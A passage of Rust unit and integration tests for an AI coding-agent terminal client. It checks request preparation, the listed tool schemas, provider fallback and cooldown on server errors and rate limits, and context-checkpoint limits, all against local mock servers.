        state.current_model = Some(ModelInfo {
            provider: "local".into(),
            id: "model".into(),
            display_name: "model".into(),
        });
        state.messages.push(Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::User,
            content: "prepare only".into(),
            tool_calls: None,
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        });
        if active {
            state.turn_lifecycle.begin();
        }
        let (tx, _rx) = tokio::sync::mpsc::unbounded_channel();
        let mut handle = None;
        start_llm_turn(&mut state, &config, &tx, &mut handle);
        handle.take().unwrap().await.unwrap();
        let snapshot = state.request_store.snapshot().unwrap();
        assert_eq!(snapshot.kind, expected);
        let rendered = format!(
            "{}{}",
            snapshot.instructions.join("\n"),
            snapshot
                .messages
                .iter()
                .map(|message| message.content.as_str())
                .collect::<Vec<_>>()
                .join("\n")
        );
        assert!(!rendered.contains("UNRELATED_GLOBAL_LESSON_CANARY"));
        assert!(!rendered.contains("UNRELATED_PREPARED_MEMORY_CANARY"));

        assert_eq!(
            (snapshot.provider.as_str(), snapshot.model.as_str()),
            ("local", "model")
        );
        assert_eq!(
            snapshot.schemas.len(),
            64 + usize::from(crate::privilege::capability_available())
        );
        assert!(snapshot
            .schemas
            .iter()
            .any(|schema| schema.name == "execute_code"));
        assert!(snapshot
            .schemas
            .iter()
            .any(|schema| schema.name == "propose_memory"));
        assert!(!snapshot
            .schemas
            .iter()
            .any(|schema| schema.name == "activate_skill"));
        assert!(snapshot
            .schemas
            .iter()
            .any(|schema| schema.name == "watch_process"));
        assert!(snapshot
            .schemas
            .iter()
            .any(|schema| schema.name == "stop_watcher"));
        for name in [
            "spawn_agent_batch",
            "await_agent_batch",
            "set_agent_spawning",
            "cancel_agent_job",
            "install_binary",
            "request_write_access",
            "plan_workflow",
        ] {
            assert!(
                snapshot.schemas.iter().any(|schema| schema.name == name),
                "missing {name}"
            );
        }
    }
}

#[test]
fn schema_warning_is_visible_once_per_report_and_keeps_inspection_available() {
    let mut state = crate::tui::test_support::test_state();
    let request = request::PreparedModelRequest::new(
        request::RequestKind::Compatibility,
        "fixture",
        "model",
        vec![],
        vec![],
        agent::client::ChatRequestOptions::default(),
    );
    let warning = "Tool fixture: constraint_dropped at /additionalProperties (1).".to_string();
    let sequence = state.request_store.record(&request, &[]);
    state
        .request_store
        .adapter_diagnostics(sequence, std::slice::from_ref(&warning));
    show_adapter_warning(&mut state);
    for (width, height) in [(60, 24), (100, 30)] {
        let screen = crate::tui::test_support::render_to_text(&state, width, height);
        assert!(screen.contains("Provider warning"), "{screen}");
        assert!(screen.contains("/request"), "{screen}");
    }
    assert!(request::render_latest_request(&state.request_store).contains(&warning));
    state.status_message = Some("Keep current status".into());
    show_adapter_warning(&mut state);
    assert_eq!(state.status_message.as_deref(), Some("Keep current status"));
    let sequence = state.request_store.record(&request, &[]);
    state
        .request_store
        .adapter_diagnostics(sequence, &[warning]);
    show_adapter_warning(&mut state);
    assert_eq!(state.status_message.as_deref(), Some("Keep current status"));
    assert_eq!(state.shown_adapter_warnings.len(), 1);
}

#[test]
fn cooldown_fallback_status_renders_route_and_reason_at_terminal_widths() {
    let mut state = crate::tui::test_support::test_state();
    apply_fallback_activation(
        &mut state,
        "primary".into(),
        "one".into(),
        "backup".into(),
        "two".into(),
        fallback::ProviderFallbackCause::ServerError,
        fallback::FallbackNotice {
            detail: String::new(),
            primary_sign_in: false,
        },
    );
    show_cooldown_fallback(&mut state, fallback::ProviderFallbackCause::ServerError, 15);
    for (width, height) in [(60, 24), (100, 30)] {
        let screen = crate::tui::test_support::render_to_text(&state, width, height);
        assert!(screen.contains("Fallback: backup/two"), "{screen}");
        assert!(screen.contains("server error cooldown (15s)"), "{screen}");
    }
    let route = state.active_turn_route.as_ref().unwrap();
    assert!(route.fallback_used);
    assert_eq!(route.primary.provider, "primary");
}

#[tokio::test]
async fn cooldown_admission_skips_primary_on_a_new_turn() {
    let (primary_url, primary_server) = test_provider_sequence(vec![
        ("503 Service Unavailable", vec![]),
        ("503 Service Unavailable", vec![]),
    ])
    .await;
    let success = b"data: {\"choices\":[{\"delta\":{\"content\":\"OK\"},\"finish_reason\":\"stop\"}]}\n\ndata: [DONE]\n\n".to_vec();
    let (backup_url, backup_server) =
        test_provider_sequence(vec![("200 OK", success.clone()), ("200 OK", success)]).await;
    let mut config = CaConfig::default();
    config.providers.clear();
    for (id, url, model) in [
        ("primary", primary_url, "one"),
        ("backup", backup_url, "two"),
    ] {
        config.providers.insert(
            id.into(),
            config::ProviderConfig {
                google: None,
                tool_schema_policy: Default::default(),
                base_url: url,
                api_key: String::new(),
                protocol: agent::ProviderProtocol::ChatCompletions,
                prompt_cache_mode: config::PromptCacheMode::Implicit,
                models: vec![model.into()],
                timeout: Default::default(),
            },
        );
    }
    config.defaults.provider = "primary".into();
    config.defaults.model = "one".into();
    config.fallbacks = vec![fallback::ProviderFallbackRule {
        provider: "primary".into(),
        model: "one".into(),
        fallback_provider: "backup".into(),
        fallback_model: "two".into(),
        causes: fallback::default_fallback_causes(),
    }];
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.active_profile = runtime::ActiveProfile::Bare;
    state.run_capabilities = runtime::RunCapabilities::for_profile(&runtime::ActiveProfile::Bare);
    state.current_model = Some(ModelInfo {
        provider: "primary".into(),
        id: "one".into(),
        display_name: "one".into(),
    });
    state.cwd = ".".into();
    let (tx, mut rx) = tokio::sync::mpsc::unbounded_channel();
    let mut handle = None;
    for turn in 0..2 {
        state.turn_lifecycle.reset();
        state.active_turn_route = None;
        state.active_turn_prompt = None;
        state.messages.push(Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::User,
            content: format!("turn {turn}"),
            tool_calls: None,
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: vec![],
        });
        start_llm_turn(&mut state, &config, &tx, &mut handle);
        handle.take().unwrap().await.unwrap();
        let events = std::iter::from_fn(|| rx.try_recv().ok()).collect::<Vec<_>>();
        assert!(events.iter().any(|event|matches!(event,StreamMsg::FallbackActivated{provider,cause:fallback::ProviderFallbackCause::ServerError,..} if provider=="backup")));
        assert!(events
            .iter()
            .any(|event| matches!(event, StreamMsg::Finish(_))));
        finish_active_usage(&state, usage::UsageOutcome::Completed);
    }
    assert_eq!(
        primary_server.await.unwrap().len(),
        2,
        "only the first turn's physical retry pair reaches primary"
    );
    assert_eq!(backup_server.await.unwrap().len(), 2);
}

#[tokio::test]
async fn cooldown_both_routes_return_retry_without_a_request() {
    let primary = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let backup = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let mut config = CaConfig::default();
    config.providers.clear();
    for (id, listener, model, seconds) in [
        ("primary", &primary, "one", 90),
        ("backup", &backup, "two", 30),
    ] {
        let provider = config::ProviderConfig {
            google: None,
            tool_schema_policy: Default::default(),
            base_url: format!("http://{}/v1", listener.local_addr().unwrap()),
            api_key: String::new(),
            protocol: agent::ProviderProtocol::ChatCompletions,
            prompt_cache_mode: config::PromptCacheMode::Implicit,
            models: vec![model.into()],
            timeout: Default::default(),
        };
        let mut headers = reqwest::header::HeaderMap::new();
        headers.insert("retry-after", seconds.to_string().parse().unwrap());
        provider_cooldown::record_http(
            provider_cooldown::RouteKey::configured(id, model, &provider)
                .await
                .unwrap(),
            429,
            &headers,
        );
        config.providers.insert(id.into(), provider);
    }
    config.defaults.provider = "primary".into();
    config.defaults.model = "one".into();
    config.fallbacks = vec![fallback::ProviderFallbackRule {
        provider: "primary".into(),
        model: "one".into(),
        fallback_provider: "backup".into(),
        fallback_model: "two".into(),
        causes: fallback::default_fallback_causes(),
    }];
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.cwd = ".".into();
    state.active_profile = runtime::ActiveProfile::Bare;
    state.run_capabilities = runtime::RunCapabilities::for_profile(&runtime::ActiveProfile::Bare);
    state.current_model = Some(ModelInfo {
        provider: "primary".into(),
        id: "one".into(),
        display_name: "one".into(),
    });
    state.messages.push(Message {
        retrieved_spans: Some(Vec::new()),
        role: Role::User,
        content: "cooldown".into(),
        tool_calls: None,
        thinking: None,
        timestamp: chrono::Utc::now(),
        response_items: vec![],
    });
    let (tx, mut rx) = tokio::sync::mpsc::unbounded_channel();
    let mut handle = None;
    start_llm_turn(&mut state, &config, &tx, &mut handle);
    handle.take().unwrap().await.unwrap();
    let events = std::iter::from_fn(|| rx.try_recv().ok()).collect::<Vec<_>>();
    let retry = events
        .iter()
        .find_map(|event| match event {
            StreamMsg::Error {
                error: agent::stream::ProviderError::Protocol(message),
                ..
            } if message.contains("Both configured") => message
                .split_once("retry in ")
                .and_then(|(_, value)| value.split_whitespace().next())
                .and_then(|value| value.parse::<u64>().ok()),
            _ => None,
        })
        .expect("both cooling routes return an actionable retry time");
    assert!(
        (1..=31).contains(&retry),
        "retry must be no later than the backup's earlier reset"
    );
    for listener in [&primary, &backup] {
        assert!(
            tokio::time::timeout(std::time::Duration::from_millis(50), listener.accept())
                .await
                .is_err()
        );
    }
}

#[tokio::test]
async fn eligible_pre_output_failure_pins_the_tool_loop_and_prompt_cache_key() {
    let (primary_url, primary_server) = test_provider_sequence(vec![
        ("503 Service Unavailable", Vec::new()),
        ("503 Service Unavailable", Vec::new()),
    ])
    .await;
    let success = concat!(
            "data: {\"type\":\"response.output_text.delta\",\"output_index\":0,\"content_index\":0,\"delta\":\"OK\"}\n\n",
            "data: {\"type\":\"response.completed\",\"response\":{\"status\":\"completed\",\"usage\":{\"input_tokens\":2,\"output_tokens\":1,\"total_tokens\":3}}}\n\n"
        )
        .as_bytes()
        .to_vec();
    let (fallback_url, fallback_server) =
        test_provider_sequence(vec![("200 OK", success.clone()), ("200 OK", success)]).await;
    let mut config = CaConfig::default();
    config.providers = std::collections::HashMap::from([
        (
            "primary".into(),
            config::ProviderConfig {
                google: None,
                tool_schema_policy: Default::default(),
                base_url: primary_url,
                api_key: String::new(),
                protocol: agent::ProviderProtocol::default(),
                prompt_cache_mode: crate::config::PromptCacheMode::Implicit,
                models: vec!["primary-model".into()],
                timeout: config::ProviderTimeoutConfig::default(),
            },
        ),
        (
            "backup".into(),
            config::ProviderConfig {
                google: None,
                tool_schema_policy: Default::default(),
                base_url: fallback_url,
                api_key: String::new(),
                protocol: agent::ProviderProtocol::OpenAiResponses,
                prompt_cache_mode: crate::config::PromptCacheMode::Implicit,
                models: vec!["backup-model".into()],
                timeout: config::ProviderTimeoutConfig::default(),
            },
        ),
    ]);
    config.defaults.provider = "primary".into();
    config.defaults.model = "primary-model".into();
    config.fallbacks = vec![fallback::ProviderFallbackRule {
        provider: "primary".into(),
        model: "primary-model".into(),
        fallback_provider: "backup".into(),
        fallback_model: "backup-model".into(),
        causes: fallback::default_fallback_causes(),
    }];
    config.model_profiles.insert(
        "backup/backup-model".into(),
        config::ModelProfile {
            reasoning_efforts: vec![config::ReasoningEffort::High],
            reasoning_request_format: Some(config::ReasoningRequestFormat::ReasoningEffort),
            ..config::ModelProfile::default()
        },
    );
    config.model_prompt_cache.insert(
        "backup/backup-model".into(),
        config::ModelPromptCacheConfig {
            request_format: Some(config::PromptCacheRequestFormat::OpenAiResponsesExplicit),
            usage_format: Some(config::PromptCacheUsageFormat::Auto),
            policy: Some(config::PromptCachePolicy::Automatic),
            ttl_seconds: None,
        },
    );

    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.active_profile = runtime::ActiveProfile::Bare;
    state.run_capabilities = runtime::RunCapabilities::for_profile(&runtime::ActiveProfile::Bare);
    state.cwd = ".".into();
    state.current_model = Some(ModelInfo {
        provider: "primary".into(),
        id: "primary-model".into(),
        display_name: "primary-model".into(),
    });
    state.reasoning_effort = Some(config::ReasoningEffort::High);
    state.messages.push(Message {
        retrieved_spans: Some(Vec::new()),
        role: Role::User,
        content: "use fallback".into(),
        tool_calls: None,
        thinking: None,
        timestamp: chrono::Utc::now(),
        response_items: Vec::new(),
    });
    let (tx, mut rx) = tokio::sync::mpsc::unbounded_channel();
    let mut handle = None;

    start_llm_turn(&mut state, &config, &tx, &mut handle);
    handle.take().unwrap().await.unwrap();
    let mut activated = false;
    while let Ok(message) = rx.try_recv() {
        match message {
            StreamMsg::FallbackActivated {
                primary_provider,
                primary_model,
                provider,
                model,
                cause,
                detail,
                primary_sign_in,
                ..
            } => {
                activated = true;
                apply_fallback_activation(
                    &mut state,
                    primary_provider,
                    primary_model,
                    provider,
                    model,
                    cause,
                    fallback::FallbackNotice {
                        detail,
                        primary_sign_in,
                    },
                );
            }
            StreamMsg::PromptToolsPrepared { tools, .. } => {
                if let Some(prompt) = state.active_turn_prompt.as_mut() {
                    prompt.canonical_tools = Some(tools);
                }
            }
            _ => {}
        }
    }
    assert!(activated);
    assert_eq!(state.fallback_provenance.len(), 1);
    assert_eq!(state.fallback_provenance[0].provider, "backup");
    assert_eq!(state.current_model.as_ref().unwrap().provider, "primary");
    assert_eq!(config.defaults.provider, "primary");
    let records = state.usage_ledger.lock().unwrap().snapshot().records;
    assert_eq!(records.len(), 2);
    assert_eq!(records[0].provider, "primary");
    assert_eq!(records[0].outcome, usage::UsageOutcome::Failed);
    assert_eq!(records[1].provider, "backup");
    assert_eq!(records[1].outcome, usage::UsageOutcome::Running);

    finish_active_usage(&state, usage::UsageOutcome::Completed);
    start_llm_turn(&mut state, &config, &tx, &mut handle);
    handle.take().unwrap().await.unwrap();
    let continuation = std::iter::from_fn(|| rx.try_recv().ok()).collect::<Vec<_>>();
    assert!(!continuation
        .iter()
        .any(|message| matches!(message, StreamMsg::FallbackActivated { .. })));
    assert!(continuation
        .iter()
        .any(|message| matches!(message, StreamMsg::Finish(_))));

    let primary_requests = primary_server.await.unwrap();
    let fallback_requests = fallback_server.await.unwrap();
    assert_eq!(primary_requests.len(), 2);
    assert_eq!(fallback_requests.len(), 2);
    for request in &fallback_requests {
        let request = String::from_utf8_lossy(request);
        assert!(request.starts_with("POST /v1/responses HTTP/1.1"));
        assert!(request.contains("\"model\":\"backup-model\""));
        assert!(request.contains("\"reasoning\":{\"effort\":\"high\"}"));
        assert!(request.contains("\"tools\":"));
    }
    let prompt_cache_keys = fallback_requests
        .iter()
        .map(|request| {
            let request = std::str::from_utf8(request).unwrap();
            let (_, body) = request.split_once("\r\n\r\n").unwrap();
            serde_json::from_str::<serde_json::Value>(body).unwrap()["prompt_cache_key"]
                .as_str()
                .unwrap()
                .to_string()
        })
        .collect::<Vec<_>>();
    assert_eq!(
        prompt_cache_keys[0], prompt_cache_keys[1],
        "the TUI main attempt and its tool continuation must share a route cache key"
    );
    let records = state.usage_ledger.lock().unwrap().snapshot().records;
    assert_eq!(records[2].kind, usage::UsageKind::ToolContinuation);
    assert_eq!(records[2].provider, "backup");

    state.turn_lifecycle.reset();
    state.active_turn_route = None;
    config.providers.get_mut("primary").unwrap().api_key =
        "${CA_FAL061_INTENTIONALLY_MISSING}".into();
    state.messages.push(Message {
        retrieved_spans: Some(Vec::new()),
        role: Role::User,
        content: "next turn".into(),
        tool_calls: None,
        thinking: None,
        timestamp: chrono::Utc::now(),
        response_items: Vec::new(),
    });
    start_llm_turn(&mut state, &config, &tx, &mut handle);
    handle.take().unwrap().await.unwrap();
    let snapshot = state.request_store.snapshot().unwrap();
    assert_eq!(snapshot.provider, "primary");
    assert_eq!(snapshot.model, "primary-model");
}

#[tokio::test]
async fn partial_output_never_falls_back() {
    let partial =
        b"data: {\"choices\":[{\"delta\":{\"content\":\"partial\"},\"finish_reason\":null}]}\n\n"
            .to_vec();
    let (primary_url, primary_server) = test_provider_sequence(vec![("200 OK", partial)]).await;
    let fallback_listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let fallback_url = format!("http://{}/v1", fallback_listener.local_addr().unwrap());
    let mut config = CaConfig::default();
    config.providers = std::collections::HashMap::from([
        (
            "primary".into(),
            config::ProviderConfig {
                google: None,
                tool_schema_policy: Default::default(),
                base_url: primary_url,
                api_key: String::new(),
                protocol: agent::ProviderProtocol::default(),
                prompt_cache_mode: crate::config::PromptCacheMode::Implicit,
                models: vec!["one".into()],
                timeout: config::ProviderTimeoutConfig::default(),
            },
        ),
        (
            "backup".into(),
            config::ProviderConfig {
                google: None,
                tool_schema_policy: Default::default(),
                base_url: fallback_url,
                api_key: String::new(),
                protocol: agent::ProviderProtocol::default(),
                prompt_cache_mode: crate::config::PromptCacheMode::Implicit,
                models: vec!["two".into()],
                timeout: config::ProviderTimeoutConfig::default(),
            },
        ),
    ]);
    config.defaults.provider = "primary".into();
    config.defaults.model = "one".into();
    config.fallbacks = vec![fallback::ProviderFallbackRule {
        provider: "primary".into(),
        model: "one".into(),
        fallback_provider: "backup".into(),
        fallback_model: "two".into(),
        causes: fallback::default_fallback_causes(),
    }];
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.cwd = ".".into();
    state.current_model = Some(ModelInfo {
        provider: "primary".into(),
        id: "one".into(),
        display_name: "one".into(),
    });
    state.messages.push(Message {
        retrieved_spans: Some(Vec::new()),
        role: Role::User,
        content: "partial".into(),
        tool_calls: None,
        thinking: None,
        timestamp: chrono::Utc::now(),
        response_items: Vec::new(),
    });
    let (tx, mut rx) = tokio::sync::mpsc::unbounded_channel();
    let mut handle = None;
    start_llm_turn(&mut state, &config, &tx, &mut handle);
    handle.take().unwrap().await.unwrap();
    let events = std::iter::from_fn(|| rx.try_recv().ok()).collect::<Vec<_>>();
    assert!(events.iter().any(|event| matches!(
        event,
        StreamMsg::Delta(agent::ChatDelta::Text(text), _) if text == "partial"
    )));
    assert!(events
        .iter()
        .any(|event| matches!(event, StreamMsg::Error { provider, .. } if provider == "primary")));
    assert!(!events
        .iter()
        .any(|event| matches!(event, StreamMsg::FallbackActivated { .. })));
    assert!(tokio::time::timeout(
        std::time::Duration::from_millis(100),
        fallback_listener.accept()
    )
    .await
    .is_err());
    assert_eq!(primary_server.await.unwrap().len(), 1);
}

#[tokio::test]
async fn fallback_failure_is_reported_for_the_backup_without_chaining() {
    let (primary_url, primary_server) = test_provider_sequence(vec![
        ("503 Service Unavailable", Vec::new()),
        ("503 Service Unavailable", Vec::new()),
    ])
    .await;
    let (backup_url, backup_server) = test_provider_sequence(vec![
        ("503 Service Unavailable", Vec::new()),
        ("503 Service Unavailable", Vec::new()),
    ])
    .await;
    let third_listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
    let third_url = format!("http://{}/v1", third_listener.local_addr().unwrap());
    let mut config = CaConfig::default();
    config.providers = std::collections::HashMap::from([
        (
            "primary".into(),
            config::ProviderConfig {
                google: None,
                tool_schema_policy: Default::default(),
                base_url: primary_url,
                api_key: String::new(),
                protocol: agent::ProviderProtocol::default(),
                prompt_cache_mode: crate::config::PromptCacheMode::Implicit,
                models: vec!["one".into()],
                timeout: config::ProviderTimeoutConfig::default(),
            },
        ),
        (
            "backup".into(),
            config::ProviderConfig {
                google: None,
                tool_schema_policy: Default::default(),
                base_url: backup_url,
                api_key: String::new(),
                protocol: agent::ProviderProtocol::default(),
                prompt_cache_mode: crate::config::PromptCacheMode::Implicit,
                models: vec!["two".into()],
                timeout: config::ProviderTimeoutConfig::default(),
            },
        ),
        (
            "third".into(),
            config::ProviderConfig {
                google: None,
                tool_schema_policy: Default::default(),
                base_url: third_url,
                api_key: String::new(),
                protocol: agent::ProviderProtocol::default(),
                prompt_cache_mode: crate::config::PromptCacheMode::Implicit,
                models: vec!["three".into()],
                timeout: config::ProviderTimeoutConfig::default(),
            },
        ),
    ]);
    config.defaults.provider = "primary".into();
    config.defaults.model = "one".into();
    config.fallbacks = vec![
        fallback::ProviderFallbackRule {
            provider: "primary".into(),
            model: "one".into(),
            fallback_provider: "backup".into(),
            fallback_model: "two".into(),
            causes: fallback::default_fallback_causes(),
        },
        fallback::ProviderFallbackRule {
            provider: "backup".into(),
            model: "two".into(),
            fallback_provider: "third".into(),
            fallback_model: "three".into(),
            causes: fallback::default_fallback_causes(),
        },
    ];
    let mut state = AppState::new(context::ShellHistory::in_memory());
    state.cwd = ".".into();
    state.current_model = Some(ModelInfo {
        provider: "primary".into(),
        id: "one".into(),
        display_name: "one".into(),
    });
    state.messages.push(Message {
        retrieved_spans: Some(Vec::new()),
        role: Role::User,
        content: "do not chain".into(),
        tool_calls: None,
        thinking: None,
        timestamp: chrono::Utc::now(),
        response_items: Vec::new(),
    });
    let (tx, mut rx) = tokio::sync::mpsc::unbounded_channel();
    let mut handle = None;

    start_llm_turn(&mut state, &config, &tx, &mut handle);
    handle.take().unwrap().await.unwrap();

    let events = std::iter::from_fn(|| rx.try_recv().ok()).collect::<Vec<_>>();
    assert_eq!(
        events
            .iter()
            .filter(|event| matches!(event, StreamMsg::FallbackActivated { .. }))
            .count(),
        1
    );
    assert!(events
        .iter()
        .any(|event| matches!(event, StreamMsg::Error { provider, .. } if provider == "backup")));
    assert_eq!(primary_server.await.unwrap().len(), 2);
    assert_eq!(backup_server.await.unwrap().len(), 2);
    assert!(tokio::time::timeout(
        std::time::Duration::from_millis(100),
        third_listener.accept()
    )
    .await
    .is_err());
}

#[tokio::test]
async fn http_fallback_allows_429_but_not_auth_route_or_protocol_failures() {
    enum Expected {
        Fallback,
        PrimaryError,
    }
    let cases = [
        ("429 Too Many Requests", Vec::new(), 2, Expected::Fallback),
        ("401 Unauthorized", Vec::new(), 1, Expected::PrimaryError),
        ("403 Forbidden", Vec::new(), 1, Expected::PrimaryError),
        ("404 Not Found", Vec::new(), 1, Expected::PrimaryError),
        (
            "200 OK",
            b"data: {not-json}\n\n".to_vec(),
            1,
            Expected::PrimaryError,
        ),
    ];
    for (status, body, attempts, expected) in cases {
        let case_id = uuid::Uuid::new_v4();
        let primary_provider = format!("http-fallback-primary-{case_id}");
        let fallback_provider = format!("http-fallback-backup-{case_id}");
        let primary_model = format!("http-fallback-one-{case_id}");
        let fallback_model = format!("http-fallback-two-{case_id}");
        let (primary_url, primary_server) = test_provider_sequence(
            (0..attempts)
                .map(|_| (status, body.clone()))
                .collect::<Vec<_>>(),
        )
        .await;
        let fallback_listener = tokio::net::TcpListener::bind("127.0.0.1:0").await.unwrap();
        let fallback_url = format!("http://{}/v1", fallback_listener.local_addr().unwrap());
        let mut config = CaConfig::default();
        config.providers = std::collections::HashMap::from([
            (
                primary_provider.clone(),
                config::ProviderConfig {
                    google: None,
                    tool_schema_policy: Default::default(),
                    base_url: primary_url,
                    api_key: String::new(),
                    protocol: agent::ProviderProtocol::default(),
                    prompt_cache_mode: crate::config::PromptCacheMode::Implicit,
                    models: vec![primary_model.clone()],
                    timeout: config::ProviderTimeoutConfig::default(),
                },
            ),
            (
                fallback_provider.clone(),
                config::ProviderConfig {
                    google: None,
                    tool_schema_policy: Default::default(),
                    base_url: fallback_url,
                    api_key: String::new(),
                    protocol: agent::ProviderProtocol::default(),
                    prompt_cache_mode: crate::config::PromptCacheMode::Implicit,
                    models: vec![fallback_model.clone()],
                    timeout: config::ProviderTimeoutConfig::default(),
                },
            ),
        ]);
        config.defaults.provider = primary_provider.clone();
        config.defaults.model = primary_model.clone();
        config.fallbacks = vec![fallback::ProviderFallbackRule {
            provider: primary_provider.clone(),
            model: primary_model.clone(),
            fallback_provider: fallback_provider.clone(),
            fallback_model: fallback_model.clone(),
            causes: fallback::default_fallback_causes(),
        }];
        let mut state = AppState::new(context::ShellHistory::in_memory());
        state.cwd = ".".into();
        state.current_model = Some(ModelInfo {
            provider: primary_provider.clone(),
            id: primary_model.clone(),
            display_name: primary_model.clone(),
        });
        state.messages.push(Message {
            retrieved_spans: Some(Vec::new()),
            role: Role::User,
            content: "status".into(),
            tool_calls: None,
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        });
        let (tx, mut rx) = tokio::sync::mpsc::unbounded_channel();
        let mut handle = None;

        if matches!(expected, Expected::Fallback) {
            let server = tokio::spawn(async move {
                let (mut stream, _) = fallback_listener.accept().await.unwrap();
                let request = read_test_http_request(&mut stream).await;
                let response = btw_complete_stream("OK");
                let headers = format!(
                        "HTTP/1.1 200 OK\r\nContent-Type: text/event-stream\r\nContent-Length: {}\r\nConnection: close\r\n\r\n",
                        response.len()
                    );
                stream.write_all(headers.as_bytes()).await.unwrap();
                stream.write_all(&response).await.unwrap();
                request
            });
            start_llm_turn(&mut state, &config, &tx, &mut handle);
            handle.take().unwrap().await.unwrap();
            let events = std::iter::from_fn(|| rx.try_recv().ok()).collect::<Vec<_>>();
            assert!(events.iter().any(|event| matches!(
                event,
                StreamMsg::FallbackActivated {
                    cause: fallback::ProviderFallbackCause::RateLimited,
                    ..
                }
            )));
            assert!(String::from_utf8_lossy(&server.await.unwrap())
                .contains(&format!("\"model\":\"{fallback_model}\"")));
        } else {
            start_llm_turn(&mut state, &config, &tx, &mut handle);
            handle.take().unwrap().await.unwrap();
            let events = std::iter::from_fn(|| rx.try_recv().ok()).collect::<Vec<_>>();
            assert!(!events
                .iter()
                .any(|event| matches!(event, StreamMsg::FallbackActivated { .. })));
            assert!(events.iter().any(
                    |event| matches!(event, StreamMsg::Error { provider, .. } if provider == &primary_provider)
                ));
            assert!(tokio::time::timeout(
                std::time::Duration::from_millis(75),
                fallback_listener.accept()
            )
            .await
            .is_err());
        }
        assert_eq!(primary_server.await.unwrap().len(), attempts);
    }
}

#[tokio::test]
async fn unknown_interactive_tool_selection_fails_before_preparation_or_provider_io() {
    let mut config = CaConfig::default_config();
    config.providers = std::collections::HashMap::from([(
        "local".into(),
        config::ProviderConfig {
            google: None,
            tool_schema_policy: Default::default(),
            base_url: "http://127.0.0.1:1/v1".into(),
            api_key: String::new(),
            protocol: agent::ProviderProtocol::default(),
            prompt_cache_mode: crate::config::PromptCacheMode::Implicit,
            models: vec!["model".into()],
            timeout: config::ProviderTimeoutConfig::default(),
        },
    )]);
    config.defaults.provider = "local".into();
    config.defaults.model = "model".into();
    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.cwd = ".".into();
    state.current_model = Some(ModelInfo {
        provider: "local".into(),
        id: "model".into(),
        display_name: "model".into(),
    });
    state.tool_policy = tool_selection::ToolSelectionPolicy::replacing(&["missing_tool"]);
    state.messages.push(Message {
        retrieved_spans: Some(Vec::new()),
        role: Role::User,
        content: "must remain local".into(),
        tool_calls: None,
        thinking: None,
        timestamp: chrono::Utc::now(),
        response_items: Vec::new(),
    });
    let (tx, mut rx) = tokio::sync::mpsc::unbounded_channel();
    let mut handle = None;

    start_llm_turn(&mut state, &config, &tx, &mut handle);
    handle.take().unwrap().await.unwrap();

    assert!(state.request_store.snapshot().is_none());
    assert!(matches!(
        rx.recv().await,
        Some(StreamMsg::ToolSelectionFailed(ref error, _))
            if error.contains("missing_tool")
    ));
    assert!(rx.try_recv().is_err());
}

#[tokio::test]
async fn checkpoint_prepares_a_typed_request_before_provider_io() {
    let mut config = CaConfig::default_config();
    config.providers = std::collections::HashMap::from([(
        "local".into(),
        config::ProviderConfig {
            google: None,
            tool_schema_policy: Default::default(),
            base_url: "http://127.0.0.1:1/v1".into(),
            api_key: "${CA_REQ053_CHECKPOINT_MISSING}".into(),
            protocol: agent::ProviderProtocol::default(),
            prompt_cache_mode: crate::config::PromptCacheMode::Implicit,
            models: vec!["model".into()],
            timeout: config::ProviderTimeoutConfig::default(),
        },
    )]);
    config.defaults.provider = "local".into();
    config.defaults.model = "model".into();

    let mut state = AppState::new(crate::context::ShellHistory::in_memory());
    state.tool_policy = tool_selection::ToolSelectionPolicy::from_cli(
        None,
        vec!["mcp__configured__tool".into()],
        Vec::new(),
    )
    .unwrap();
    state.current_model = Some(ModelInfo {
        provider: "local".into(),
        id: "model".into(),
        display_name: "model".into(),
    });
    for (role, content) in [(Role::User, "question"), (Role::Assistant, "answer")] {
        state.messages.push(Message {
            retrieved_spans: Some(Vec::new()),
            role,
            content: content.into(),
            tool_calls: None,
            thinking: None,
            timestamp: chrono::Utc::now(),
            response_items: Vec::new(),
        });
    }
    let (tx, _rx) = tokio::sync::mpsc::unbounded_channel();
    start_context_checkpoint(
        &mut state,
        &config,
        &tx,
        Some(context::ContextCheckpointRequest::Standard { focus: None }),
    )
    .unwrap()
    .await
    .unwrap();

    let snapshot = state.request_store.snapshot().unwrap();
    assert_eq!(
        snapshot.kind,
        crate::request::RequestKind::ContextCheckpoint
    );
    assert_eq!(
        (snapshot.provider.as_str(), snapshot.model.as_str()),
        ("local", "model")
    );
    config.model_context.insert(
        "local/small".into(),
        config::ModelContextConfig {
            context_window_tokens: Some(100),
            compact_at_tokens: Some(40),
        },
    );
    config.model_context.insert(
        "local/large".into(),
        config::ModelContextConfig {
            context_window_tokens: Some(8_000),
            compact_at_tokens: Some(6_000),
        },
    );
    state.current_model = Some(ModelInfo {
        provider: "local".into(),
        id: "large".into(),
        display_name: "large".into(),
    });
    state.active_turn_route = Some(fallback::TurnProviderRoute::primary("local", "small"));
    assert_eq!(context_limits(&state, &config).0, Some(100));
    state.active_turn_route = Some(fallback::TurnProviderRoute {
        primary: fallback::ProviderRoute {
            provider: "local".into(),
            model: "small".into(),
        },
        active: fallback::ProviderRoute {
            provider: "local".into(),
            model: "large".into(),
        },
        fallback_used: true,
    });
    assert_eq!(context_limits(&state, &config).0, Some(8_000));
    state.active_turn_route = Some(fallback::TurnProviderRoute::primary("local", "small"));
    assert_eq!(context_limits(&state, &config).0, Some(100));
    let previous = state.context_checkpoint.clone();
    state.context_breakdown = Some(context::ContextBreakdown {
        source: context::ContextBreakdownSource::Prepared,
        instructions: 0,
        skills: 0,
        built_in_tools: 0,
        mcp_tools: 0,
        checkpoint: 0,
        conversation: 1_000,
        attachments: 0,
        total: 1_000,
        mcp_prepared: true,
    });
    assert!(start_context_checkpoint(&mut state, &config, &tx, None).is_none());
    assert_eq!(state.context_checkpoint, previous);
